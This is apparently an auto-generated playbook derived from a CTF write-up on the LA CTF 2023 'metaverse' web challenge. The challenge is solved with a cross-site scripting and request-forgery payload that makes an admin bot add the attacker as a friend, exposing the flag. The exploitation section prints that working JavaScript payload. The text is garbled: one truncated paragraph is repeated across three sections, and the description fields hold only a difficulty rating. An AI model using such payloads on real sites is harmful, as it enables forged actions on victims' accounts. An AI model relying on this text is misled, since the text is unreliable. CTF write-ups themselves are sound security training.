# metaverse

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FD473AFA876A9967`
> Repository: siunam321/CTF-Writeups
> Original path: LA-CTF-2023/Web/metaverse/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2023/Web/metaverse/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** LA CTF 2023
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆ 346 solves / 236 points

## Concept

Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆ 346 solves / 236 points

## Objective

Reproduce the documented solution for metaverse and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

file

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: But before we look at that JavaScript source code, let's check out the home page: Oof, it hurts my eyes. Anyway, when we go to /, it redirects us to /login. In here, we can login to meta, and register a meta account. Let's try to register an account: As you can see, we can add a friend to metafriend, and create a new metapost. We can try to add a friend: In here, we see the username and display name is being _reflected_ to the page. Then, we can try to

```bash
┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/metaverse)-[2023.02.11|12:21:45(HKT)]
└> file index.js
index.js: JavaScript source, ASCII text
```

**Expected:** we see the username and display name is being _reflected_ to the page.

### enumeration: Enumeration (command 2)

In this challenge, we can download a file: But before we look at that JavaScript source code, let's check out the home page: Oof, it hurts my eyes. Anyway, when we go to /, it redirects us to /login. In here, we can login to meta, and register a meta account. Let's try to register an account: As you can see, we can add a friend to metafriend, and create a new metapost. We can try to add a friend: In here, we see the username and display name is being _reflected_ to the page. Then, we can try to

```js
const express = require("express");
const path = require("path");
const fs = require("fs");
const cookieParser = require("cookie-parser");
const { v4: uuid } = require("uuid");
```

**Expected:** we see the username and display name is being _reflected_ to the page.

### enumeration: Enumeration (command 3)

In this challenge, we can download a file: But before we look at that JavaScript source code, let's check out the home page: Oof, it hurts my eyes. Anyway, when we go to /, it redirects us to /login. In here, we can login to meta, and register a meta account. Let's try to register an account: As you can see, we can add a friend to metafriend, and create a new metapost. We can try to add a friend: In here, we see the username and display name is being _reflected_ to the page. Then, we can try to

```js
const flag = process.env.FLAG;
const port = parseInt(process.env.PORT) || 8080;
const adminpw = process.env.ADMINPW || "placeholder";
```

**Expected:** we see the username and display name is being _reflected_ to the page.

### exploitation: Exploitation

In this challenge's description, we can send a URL to the admin bot to view our metapost: So, we need to find some client-side vulnerability, like XSS (Cross-Site Scripting), CSRF (Cross-Site Request Forgery).* This would enable us to read the bot's cookie. However, remeber the cookie's HttpOnly attribute is set to true? That being said, we can't use the JavaScript document.cookie API to access the admin bot's cookie: Luckly, the flag is the admin bot's display name, if we somehow leak it, we ca

Documented artifact:

    // Wait the window is fully loaded
    window.onload = function (){
        var username = 'siunam';

        // Construct the require POST parameters
        var data = 'username=' + encodeURIComponent(username);

        // Add our username to friend list upon visit
        fetch('https://metaverse.lac.tf/friend',
            {
                method: 'POST',
                mode: 'no-cors',
                body: data,
                headers: {
                    "Content-Type": "application/x-www-form-urlencoded",
                }
            }
        )
    };

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `LA-CTF-2023/Web/metaverse/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2023/Web/metaverse/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
